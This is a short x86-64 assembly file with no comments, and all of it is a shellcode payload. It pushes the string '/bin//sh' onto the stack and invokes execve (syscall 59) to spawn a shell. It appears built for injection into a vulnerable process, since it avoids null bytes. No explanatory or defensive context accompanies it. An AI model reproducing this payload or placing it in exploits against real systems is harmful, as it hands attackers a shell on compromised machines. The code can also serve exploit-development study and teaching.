.global _start
.hidden _start

.section .text

_start:
    xor %rax, %rax
    push %rax
    mov $0x68732f2f6e69622f, %rbx
    push %rbx
    mov %rsp, %rdi
    push %rax
    push %rdi
    mov %rsp, %rsi
    mov $59, %al
    syscall

.section .note.GNU-stack,"",@progbits